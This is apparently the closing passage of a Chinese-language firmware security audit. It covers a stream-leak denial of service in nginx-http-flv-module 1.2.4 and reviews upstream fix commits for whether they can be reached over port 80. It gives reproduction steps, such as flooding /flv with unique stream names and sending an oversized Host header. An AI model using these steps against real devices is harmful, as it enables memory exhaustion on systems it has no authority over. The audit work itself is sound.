| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | `GET /dashboard.php` | 302 | 302 |
| 对照 A | 100 × `/flv` 同名 | `<stream>` +1（首个名字） | +1 |
| 对照 B | 100 × `/flv` 同名（重复） | 不变 | 不变 |
| 泄漏 A | 200 × `/flv` 唯一名字 | +200，关连接后保持 | +200，保持 |
| 泄漏 B | 200 × `/flv` 再 200 唯一名字 | 再 +200 | +200 |
| 内存 | worker `VmRSS` | 上升 | +160 kB（400 唯一名字） |
| 存活 | `GET /dashboard.php` | 302 | 302 |

## 7. 本轮上游 v1.2.4 → v1.2.15 修复记录比对（逐条排查，未出条目的如实记录）

> 说明：本节候选来自 ENC1 20260930 同源代码面的上一轮审计记录；ENC2 本轮未对该节各项逐条重测，本节不作为本条结论的依据。

对 `winshining/nginx-http-flv-module` v1.2.4..v1.2.15（247 commits）里所有
fix/crash/overflow/loop/uaf 类提交，用"被删行是否仍存在于 v1.2.4 源码"做了适用性筛选，
再按 80 端口 `/flv`（无 publisher 的单向订阅路径）可达性逐一实测/判定：

- **facb13cd（2019-05-28，stream 泄漏）→ 即本条，已出条目。**
- `f855fd87`（2026-06-13，空指针崩溃，`r->headers_in.host` 无 NULL 检查）→ 上一轮已交付
  `VULN-flvlive-null-deref-dos`，不重复。
- `5cb0bf30`（2026-06-13，tc_url 缓冲区 `NGX_RTMP_MAX_URL` → `-1`）：1.2.4 中
  `*ngx_snprintf(v.tc_url, NGX_RTMP_MAX_URL, "http://%V/%V", …) = 0;` 在格式化长度 ≥256 时
  会向 `v.tc_url[256]` 写 1 字节 0。`ngx_rtmp_connect_t` 字段顺序为
  `… tc_url[256]; double acodecs; …`（ARM EABI 8 字节对齐，tc_url 偏移 840，acodecs 偏移 1096），
  该字节落在 `acodecs` 最低字节；而 `ngx_http_flv_live_connect_init()` 先
  `ngx_memzero(&v, …)`，`acodecs` 恒为 0，写 0 等于无变化。**实测**：发
  `Host: h*300` + `app=live`（`http://h…/live` 长度 308 > 256）→ 请求正常走完 notify/join
  （日志与前轮一致），worker 无崩溃、无行为差异。结论：**越界写存在但无可观测影响**
  （理论候选，< 7.0，未出条目）。
- `454cd040`（2019-08-24，heap-use-after-free）：1.2.4 的 `ngx_http_flv_live_free_request()`
  在 `ngx_http_free_request(r, 0)` 之后仍读 `r->connection`（`r` 在其 own pool 里，已被
  `ngx_destroy_pool` 释放）。实测正常的 `/flv` 连接断开路径会走到该函数（日志
  `disconnect` → `deleteStream`），但 `r->connection` 所在内存未被复用，读到的仍是原
  `c`；worker 未崩溃，重复数百次未见异常。**仅 ASAN 级 UAF，无实测影响**，未出条目。
- `14145284`（2019-04-22，HTTP/1.0 响应）：1.2.4 对 HTTP/1.0 客户端也发 chunked 分帧
  （协议正确性问题，非内存）；且本固件无 publisher 时 `/flv` 不回响应字节。未出条目。
- `49571b25`/`721bc89`（#86，IPv4/IPv6 地址族匹配）、`5e1a6b6`（#85，on_update 回调
  `e->data` 用错 → worker SIGSEGV）：#85 只有在配置了 `on_update` 时才可达，
  本固件 `rtmp.conf` 只配了 `on_publish`/`on_play`（无 on_update）→ 不可达；
  #86 是功能修复（`failed to find configured port` 500），非安全问题。
- `14145284` 之外的 `#115` 系列（`c09ffa98`/`8baf9a80`/`dca58476`，时间戳偏移）、
  `eff2e7db`、`71b2db05`（定时器/stat 缓冲）、`6f733fa7`（meta 解析）、
  `2c7e1d15`（无 meta 流崩溃）、`66ab9f6`（纯音频）、gop_cache 一系列修复
  （`90bef0c4`/`4a931c05`/`317d1cc7`/`81ec349b`/`f545c4cb`/`1e52080d`…）、
  `35155cb9`/`5b4f4e32`（codec header）：都需要**有 publisher 在推流**才有数据面，
  而 1935 端口没有发布到宿主，80 端口的 `/flv` 只做订阅 → 实测不可达。
- `4db814b0`（chunk_size 缓冲越界，RTMP 协议解析）、`2152b5b4`（AMF 嵌套深度栈溢出，
  修 #286）、`7485e34e`（mp4 解析死循环）、`7779bd64`（reload 崩溃）、
  `b89c1acc`（rtmp_socket_dir）、`0d1c8324`（relay）、`a2a14841`（配置内存泄漏）等：
  要求 RTMP 协议输入 / relay / auto_push / record / hls / stat 等 80 端口不可达的入口；
  `/flv` 的 `ngx_http_flv_live_read_handler()` 只 `recv()` 后丢弃（不进 `ngx_rtmp_recv()`），
  无法向 RTMP 解析器喂数据。未出条目。
- `8331ae3f`（alloc 失败路径空指针）、`0bdf6922`（2025，补充 palloc NULL 检查）、
  `5471995a`/`0fc26b5e`（init_session 内存泄漏）：需要 malloc 失败，不可由网络请求控制。
- `14145284` 相关无；`2ce2df64`（`nmsg` 算术）行为差异非安全。
- nginx 1.22.1 自身在 80 端口可达的其它 path：
  - `/files/`、`/usb/` 的 `mp4;`（alias `/root/usb/`，容器内为空目录）：`mp4` 指令由内置
    `ngx_http_mp4_module` 处理；CVE-2022-41741/41742 在 1.22.1 已修复（NVD："before versions
    1.23.2 and 1.22.1"），CVE-2024-7347 为 mp4 越界读（CVSS 3.1 4.7 < 7.0），且无文件可读、
    `/root/usb/` 内无文件可构造。未出条目。
  - `nginx_mod_h264_streaming 2.2.7` 虽然编入（`ngx_http_h264_streaming_module` 符号存在），
    但它的 `mp4` 指令注册在 `ngx_http_mp4_module` 之后（模块列表顺序），被内置模块抢占，
    `ngx_streaming_handler` 不可达 → 其代码无输入面。未出条目。
  - `/live/` 只是 `rewrite … http://$host:8090/$1 permanent` 的 302 跳转；`/webrtc`→8081、
    `/socket.io`→7857、`/logger.io`→7859、`/RPC*`→Qt 守护进程（另一 agent 面）。
    其它 nginx 监听端口 8888/8801/8802/88/1935 均未发布到宿主，80 端口也没有到它们的
    TCP 代理（`/flv` 是进程内 RTMP 会话）→ 不可达。

## 8. 参考

- 固件 `/usr/nginx/conf/web.conf`（`location /flv { flv_live on; ... }`）、
  `/usr/nginx/conf/rtmp.conf`（`listen 1935`、`application live { on_play http://127.0.0.1/link/rtmpAuth.php; on_publish …; }`）、
  `/usr/nginx/conf/nginx.conf`（`worker_processes 1`、`listen 8888` + `location /stat { rtmp_stat all; }`）
- 固件 `/usr/nginx/sbin/nginx`（解包内存镜像 configure 串
  `--add-module=../nginx-http-flv-module-1.2.4 --add-module=../nginx_mod_h264_streaming-2.2.7
  --with-http_mp4_module`；stat 字符串 `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）
- 上游源码 `winshining/nginx-http-flv-module` v1.2.4：
  `ngx_http_flv_live_module.c`（`ngx_http_flv_live_close_stream()` / `ngx_http_flv_live_join()` /
  `ngx_http_flv_live_play()`）、`ngx_rtmp_live_module.c`（`ngx_rtmp_live_close_stream()` /
  `ngx_rtmp_live_get_stream()`，`idle_streams` 默认 1）、`ngx_rtmp_notify_module.c`（on_play）
- 上游修复 commit：`facb13cd01b2b649cbeba0f4099c66df926227b2`（2019-05-28，
  "some data won't be freed after stopping a sub without a pub but with 'idle_streams' on"）
- 相关已交付条目：`VULN-flvlive-null-deref-dos`（同一 `/flv` 面的另一根因，不重复）
